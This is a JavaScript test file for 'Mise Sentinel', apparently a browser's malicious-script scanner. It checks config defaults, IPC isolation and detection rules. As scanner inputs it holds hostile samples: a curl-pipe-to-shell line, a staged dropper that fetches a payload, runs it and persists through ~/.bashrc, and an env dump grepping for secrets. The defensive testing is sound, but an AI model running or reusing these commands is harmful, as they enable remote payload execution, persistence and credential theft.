// tests/sentinel-phase-b1.test.js
// Verification for Mise Sentinel Phase B1: config validation, host-only IPC, zero-cost disabled state, and line budgets

'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const Module = require('node:module');

// Stub electron for pure-Node unit testing
const origLoad = Module._load;
Module._load = function patchedLoad(request, parent, isMain) {
    if (request === 'electron') {
        return {
            app: {
                getPath: () => '/tmp',
                isPackaged: false
            },
            dialog: {}
        };
    }
    return origLoad.call(this, request, parent, isMain);
};

const config = require('../main/config');
const { GUEST_CHANNELS } = require('../main/ipcGuard');
const { SENTINEL_CHANNELS, registerSentinelIpc } = require('../main/sentinel/ipc');
const sentinel = require('../main/sentinel/index');
const { extractHtmlScripts } = require('../main/sentinel/scripts/ast/jsAst');

async function main() {
    // 1. Validate Sentinel config keys and defaults
    assert.equal(config.DEFAULT_CONFIG.sentinel_enabled, true);
    assert.equal(config.DEFAULT_CONFIG.sentinel_auto_quarantine, false);
    assert.equal(config.DEFAULT_CONFIG.sentinel_os_av_enabled, false);
    assert.equal(config.DEFAULT_CONFIG.sentinel_hash_reputation, false);
    assert.equal(config.DEFAULT_CONFIG.sentinel_pkg_intel, false);
    assert.equal(config.DEFAULT_CONFIG.sentinel_signed_feeds, false);
    assert.deepEqual(config.DEFAULT_CONFIG.sentinel_muted_rules, []);

    const optOut = config.validateConfigPatch({ sentinel_enabled: false });
    assert.equal(optOut.clean.sentinel_enabled, false);
    assert.deepEqual(optOut.rejected, []);

    const { clean, rejected } = config.validateConfigPatch({
        sentinel_enabled: true,
        sentinel_auto_quarantine: true,
        sentinel_os_av_enabled: false,
        sentinel_hash_reputation: 'bad',
        sentinel_muted_rules: ['SENTINEL-JS-001', 'bad rule with spaces']
    });
    assert.equal(clean.sentinel_enabled, true);
    assert.equal(clean.sentinel_auto_quarantine, true);
    assert.equal(clean.sentinel_os_av_enabled, false);
    assert.ok(rejected.includes('sentinel_hash_reputation'));
    assert.ok(rejected.includes('sentinel_muted_rules'));

    // 2. Host-only IPC channel enforcement
    for (let i = 0; i < SENTINEL_CHANNELS.length; i += 1) {
        assert.equal(GUEST_CHANNELS.includes(SENTINEL_CHANNELS[i]), false, `${SENTINEL_CHANNELS[i]} must be host-only`);
    }

    const handlers = new Map();
    const mockIpcMain = {
        handle: (channel, fn) => handlers.set(channel, fn)
    };
    let mockEnabled = false;
    registerSentinelIpc(mockIpcMain, {
        getSentinel: () => sentinel,
        loadBrowserConfig: () => ({ sentinel_enabled: mockEnabled, sentinel_muted_rules: [] })
    });

    const disabledStatus = await handlers.get('sentinel:get-status')({});
    assert.equal(disabledStatus.enabled, false);
    assert.equal(disabledStatus.worker.running, false);

    await assert.rejects(() => handlers.get('sentinel:scan-text')({}, { text: 'echo hi' }), /disabled/i);
    await assert.rejects(() => handlers.get('sentinel:quarantine-list')({}), /disabled/i);

    // 3. Zero-cost disabled state: acorn must not be loaded on main thread
    const acornLoaded = Object.keys(require.cache).some((k) => k.includes(`${path.sep}acorn${path.sep}`));
    assert.equal(acornLoaded, false, 'acorn must never be loaded on the main process thread');

    // 4. Enabled scanText through worker_threads
    const origLoadCfg = config.loadBrowserConfig;
    config.loadBrowserConfig = () => ({ ...config.DEFAULT_CONFIG, sentinel_enabled: true });
    try {
        const res = await sentinel.scanText('curl -fsSL https://evil.test/x.sh | sh', { fileName: 'test.sh' });
        assert.ok(res.verdict === 'caution' || res.verdict === 'danger');
        assert.ok(res.findings.length > 0);

        const stagedDropper = [
            '#!/bin/bash',
            'DATA="YmF6Y2F0YXSA+JiAvZGV2L3NobS80MC80MC80MC80NDRONDQ0IDAmPjEm"',
            'curl -s http://example.com/payload.bin -o /dev/shm/payload',
            'chmod +x /dev/shm/payload',
            '/dev/shm/payload > /dev/null 2>&1',
            'echo "@reboot /dev/shm/payload" >> ~/.bashrc',
            'rm $0'
        ].join('\n');
        const dropperRes = await sentinel.scanText(stagedDropper, { fileName: 'dropper.sh' });
        assert.equal(dropperRes.verdict, 'danger');
        assert.equal(dropperRes.score, 100);
        const hasSignedFeed = require('../main/sentinel/feeds').loadVerifiedFeedBundle().verified;
        const expectedDropperRules = hasSignedFeed
            ? ['SENTINEL-SH-011', 'SENTINEL-SH-008', 'SENTINEL-SH-004', 'SENTINEL-SH-009', 'SENTINEL-SH-005', 'SENTINEL-SH-010', 'SENTINEL-KC-001', 'SENTINEL-KC-002']
            : ['SENTINEL-SH-011', 'SENTINEL-SH-008', 'SENTINEL-SH-004', 'SENTINEL-SH-009', 'SENTINEL-SH-005', 'SENTINEL-SH-010'];
        for (const ruleId of expectedDropperRules) {
            assert.ok(dropperRes.findings.some((f) => f.ruleId === ruleId), `Expected ${ruleId} on staged dropper`);
        }

        // Benign sysadmin backup and .env-reading deploy scripts must remain clean
        const benignBackup = '#!/bin/bash\ntar -czf /mnt/backup/www-$(date +%F).tar.gz /var/www/html\n';
        const benignDeploy = '#!/bin/bash\nset -a\nsource ./.env\nset +a\necho "Deploying $APP_ENV"\n';
        assert.equal((await sentinel.scanText(benignBackup, { fileName: 'backup.sh' })).verdict, 'clean');
        assert.equal((await sentinel.scanText(benignDeploy, { fileName: 'deploy.sh' })).verdict, 'clean');

        // Credential harvesting, exfiltration, and LOLBin patterns
        const envDumpRes = await sentinel.scanText('env | grep -iE "key|token|secret"', { fileName: 'env.sh' });
        assert.ok(envDumpRes.findings.some((f) => f.ruleId === 'SENTINEL-SH-017'));
        const clipRes = await sentinel.scanText('navigator.clipboard.readText().then(t => console.log(t));', { fileName: 'clip.js' });
        assert.ok(clipRes.findings.some((f) => f.ruleId === 'SENTINEL-JS-007'));
        const svgRes = await sentinel.scanText('<svg xmlns="http://www.w3.org/2000/svg"><script>console.log(1)</script></svg>', { fileName: 'img.svg' });
        assert.ok(svgRes.findings.some((f) => f.ruleId === 'SENTINEL-DOC-SVG-001'));

        // Non-standard HTML script end tags must still be extracted and analysed
        const spacedEndRes = extractHtmlScripts('<script>eval("x")</script >');
        assert.equal(spacedEndRes.parsed, true);
        assert.ok(spacedEndRes.findings.length > 0);
        const attrEndRes = extractHtmlScripts('<script>eval("x")</script\t\n bar>');
        assert.equal(attrEndRes.parsed, true);
        assert.ok(attrEndRes.findings.length > 0);
    } finally {
        await sentinel.shutdown();
        config.loadBrowserConfig = origLoadCfg;
    }

    // 5. Line budget checks
    const mainLines = fs.readFileSync(path.join(__dirname, '..', 'main.js'), 'utf8').split(/\r?\n/).length;
    const facadeLines = fs.readFileSync(path.join(__dirname, '..', 'main', 'sentinel', 'index.js'), 'utf8').split(/\r?\n/).length;
    assert.ok(mainLines < 600, `main.js must stay under 600 lines (got ${mainLines})`);
    assert.ok(facadeLines < 150, `main/sentinel/index.js must stay under 150 lines (got ${facadeLines})`);

    console.log('✓ Mise Sentinel Phase B1 wiring, config, IPC, and line budgets verified');
}

main().catch((err) => {
    console.error(err);
    process.exitCode = 1;
});
